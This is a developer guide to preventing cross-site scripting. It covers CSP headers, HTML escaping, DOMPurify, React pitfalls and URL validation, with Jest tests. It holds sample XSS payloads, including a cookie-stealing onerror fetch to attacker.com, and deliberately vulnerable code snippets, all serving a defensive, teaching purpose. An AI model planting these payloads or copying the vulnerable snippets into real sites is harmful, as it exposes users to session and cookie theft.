# XSS (Cross-Site Scripting) Prevention Pattern

## Overview

XSS attacks inject malicious scripts into web pages to steal data or hijack sessions. This document explains prevention mechanisms.

## How XSS Works

### Stored XSS

```
1. Attacker submits: Comment: <img src=x onerror="stealCookie()">
2. Comment saved to database
3. When user views page, script executes
4. Cookie sent to attacker's server
```

### Reflected XSS

```
1. Attacker creates link: https://site.com/search?q=<script>alert('xss')</script>
2. Victim clicks link
3. Parameter reflected in page without encoding
4. Script executes in victim's browser
```

### DOM-based XSS

```javascript
// Vulnerable code
const name = location.hash.slice(1);
document.getElementById('greeting').innerHTML = `Hello ${name}`;

// Attacker link: site.com#<img src=x onerror="alert(1)">
// Script executes
```

## Prevention Strategies

### 1. Content Security Policy (CSP)

**Set by backend** (`middleware/security.ts`):
```typescript
app.use(helmet({
  contentSecurityPolicy: {
    directives: {
      defaultSrc: ["'self'"],              // Only same-origin
      scriptSrc: ["'self'"],               // No inline scripts
      styleSrc: ["'self'", "'unsafe-inline'"],
      imgSrc: ["'self'", 'data:', 'https:'],
      connectSrc: ["'self'"],              // Only same-origin fetch
      fontSrc: ["'self'"],
      objectSrc: ["'none'"],               // No plugins
      mediaSrc: ["'self'"],
      frameSrc: ["'none'"]                 // No iframes
    }
  }
}));
```

**What CSP does**:
- Blocks inline scripts: `<script>alert(1)</script>` ❌
- Blocks event handlers: `<img onerror="alert(1)">` ❌
- Blocks external scripts from unknown sources
- Allows only sources in whitelist

**CSP Header sent**:
```
Content-Security-Policy: default-src 'self'; script-src 'self'; ...
```

### 2. HTML Entity Encoding

**Never trust user input in HTML context**:

```typescript
// ❌ VULNERABLE
<div>{userComment}</div>
// If userComment = "<img src=x onerror='alert(1)'>"
// Renders as HTML and script executes!

// ✅ SAFE
<div>{escapeHtml(userComment)}</div>
// Renders as text: "&lt;img src=x onerror='alert(1)'&gt;"
```

**Implementation** (`utils/security.ts`):
```typescript
export const escapeHtml = (text: string): string => {
  const map: Record<string, string> = {
    '&': '&amp;',
    '<': '&lt;',
    '>': '&gt;',
    '"': '&quot;',
    "'": '&#039;',
    '/': '&#x2F;'
  };
  return text.replace(/[&<>"'\/]/g, (char) => map[char]);
};
```

**Character mapping**:
| Character | Encoded | Why |
|-----------|---------|-----|
| `&` | `&amp;` | Start of entity |
| `<` | `&lt;` | HTML tag start |
| `>` | `&gt;` | HTML tag end |
| `"` | `&quot;` | Attribute delimiter |
| `'` | `&#039;` | Attribute delimiter |
| `/` | `&#x2F;` | Path separator |

### 3. Context-Aware Encoding

**Encoding depends on context**:

```typescript
// HTML Context
<div>{escapeHtml(userInput)}</div>

// Attribute Context
<img alt={escapeHtml(userInput)} />
<div data-name={escapeHtml(userInput)} />

// JavaScript Context
const data = JSON.stringify(userInput);  // Escape properly
<script>const x = ${JSON.stringify(userInput)}</script>

// URL Context
<a href={encodeURIComponent(userInput)} />

// CSS Context
<div style={{ color: sanitizeCSS(userInput) }} />
```

### 4. DOMPurify for Sanitization

**When you must allow HTML**:

```typescript
import DOMPurify from 'dompurify';

// Strip dangerous elements
const clean = DOMPurify.sanitize(userHTML, {
  ALLOWED_TAGS: ['b', 'i', 'em', 'strong', 'p', 'br'],
  ALLOWED_ATTR: []
});

// Usage
<div dangerouslySetInnerHTML={{ __html: clean }} />
```

**Configuration**:
```typescript
DOMPurify.sanitize(html, {
  ALLOWED_TAGS: ['b', 'i', 'p'],      // Whitelist tags
  ALLOWED_ATTR: ['class', 'id'],      // Whitelist attributes
  KEEP_CONTENT: true,                  // Keep text inside removed tags
  FORCE_BODY: true                     // Wrap in body
});
```

### 5. React Security

**React escapes by default**:

```typescript
// ✅ SAFE - React escapes
<div>{userInput}</div>

// ❌ DANGEROUS - React doesn't escape
<div dangerouslySetInnerHTML={{ __html: userInput }} /></div>

// ✅ SAFE - Use DOMPurify first
const clean = DOMPurify.sanitize(userInput);
<div dangerouslySetInnerHTML={{ __html: clean }} />
```

**Safe properties**:
```typescript
// ✅ These are safe
<img alt={userInput} />
<input placeholder={userInput} />
<button title={userInput} />

// ❌ These are NOT safe
<div dangerouslySetInnerHTML={{ __html: userInput }} />
<iframe srcdoc={userInput} />
<script>{userInput}</script>
```

### 6. Secure Event Handlers

**Don't execute user input in events**:

```typescript
// ❌ DANGEROUS
<div onClick={() => eval(userInput)} />

// ✅ SAFE
<div onClick={() => handleUserAction(userInput)} />
```

### 7. URL Validation

**Prevent javascript: and data: URLs**:

```typescript
export const isSafeUrl = (url: string): boolean => {
  try {
    const parsed = new URL(url, window.location.origin);
    const protocol = parsed.protocol;

    // Reject dangerous protocols
    if (protocol === 'javascript:' || protocol === 'data:') {
      return false;
    }

    // Only allow http/https
    return protocol === 'http:' || protocol === 'https:';
  } catch {
    return false;
  }
};

// Usage
const href = isSafeUrl(userUrl) ? userUrl : '#';
<a href={href} />
```

## XSS Attack Scenarios

### ❌ Vulnerable Comment Display

```typescript
// Vulnerable component
function Comment({ text }) {
  return <div dangerouslySetInnerHTML={{ __html: text }} />;
}

// Attack
<Comment text="<img src=x onerror='fetch(\"http://attacker.com?c=\" + document.cookie)'>"/>
// Cookie stolen!
```

### ✅ Secure Comment Display

```typescript
import DOMPurify from 'dompurify';

function Comment({ text }) {
  const clean = DOMPurify.sanitize(text, {
    ALLOWED_TAGS: ['b', 'i', 'em', 'strong'],
    ALLOWED_ATTR: []
  });
  return <div dangerouslySetInnerHTML={{ __html: clean }} />;
}
```

### ❌ Vulnerable Link

```typescript
function Link({ href, text }) {
  return <a href={href}>{text}</a>;
}

// Attack
<Link href="javascript:alert('xss')" text="Click me" />
// Script executes when clicked
```

### ✅ Secure Link

```typescript
import { isSafeUrl } from '../utils/security';

function Link({ href, text }) {
  const safeHref = isSafeUrl(href) ? href : '#';
  return <a href={safeHref}>{text}</a>;
}
```

## Testing XSS Prevention

### XSS Test Cases

```typescript
describe('XSS Prevention', () => {
  const xssPayloads = [
    '<img src=x onerror="alert(1)">',
    '<script>alert(1)</script>',
    '"><script>alert(1)</script>',
    '<svg onload="alert(1)">',
    'javascript:alert(1)',
    '<iframe src="javascript:alert(1)">',
    '<body onload="alert(1)">',
    '<marquee onstart="alert(1)">',
  ];

  test('escapeHtml prevents XSS', () => {
    xssPayloads.forEach(payload => {
      const escaped = escapeHtml(payload);
      expect(escaped).not.toContain('<script>');
      expect(escaped).not.toContain('onerror');
      expect(escaped).not.toContain('onload');
    });
  });

  test('DOMPurify sanitizes HTML', () => {
    xssPayloads.forEach(payload => {
      const clean = DOMPurify.sanitize(payload);
      expect(clean).toBe('');  // Should remove everything
    });
  });

  test('isSafeUrl prevents javascript: URLs', () => {
    expect(isSafeUrl('javascript:alert(1)')).toBe(false);
    expect(isSafeUrl('data:text/html,<script>alert(1)</script>')).toBe(false);
    expect(isSafeUrl('https://example.com')).toBe(true);
  });
});
```

## Security Headers

**All recommended headers**:

```typescript
app.use(helmet({
  // Prevent clickjacking
  frameguard: { action: 'deny' },
  
  // Prevent MIME sniffing
  noSniff: true,
  
  // Enable XSS filter (deprecated but still helps)
  xssFilter: true,
  
  // CSP (most important for XSS)
  contentSecurityPolicy: {
    directives: {
      defaultSrc: ["'self'"],
      scriptSrc: ["'self'"],
      styleSrc: ["'self'", "'unsafe-inline'"],
      objectSrc: ["'none'"],
      frameSrc: ["'none'"]
    }
  }
}));
```

## Best Practices

1. **Default Escape**: Always escape user input by default
2. **Context Matters**: Different contexts need different encoding
3. **CSP Headers**: Set strong CSP headers
4. **Validate Input**: Also validate on backend
5. **Limited HTML**: Only allow necessary HTML tags
6. **Update Libraries**: Keep dependencies updated
7. **Security Headers**: Use Helmet.js
8. **Test Regularly**: Use automated security scanners

## Checklist

- ✅ Escape all user input in templates
- ✅ Set strong CSP headers
- ✅ Validate URLs (reject javascript:, data:)
- ✅ Use DOMPurify for user-generated HTML
- ✅ Avoid dangerouslySetInnerHTML when possible
- ✅ Sanitize on backend before storing
- ✅ Use secure templating libraries
- ✅ Enable X-Frame-Options header
- ✅ Enable X-Content-Type-Options header
- ✅ Regular security testing

## References

- [OWASP XSS Prevention](https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html)
- [Content Security Policy](https://developer.mozilla.org/en-US/docs/Web/HTTP/CSP)
- [DOMPurify Documentation](https://github.com/cure53/DOMPurify)
- [CWE-79: XSS](https://cwe.mitre.org/data/definitions/79.html)
- [OWASP Testing for XSS](https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/07-Input_Validation_Testing/01-Testing_for_Reflected_Cross_Site_Scripting)
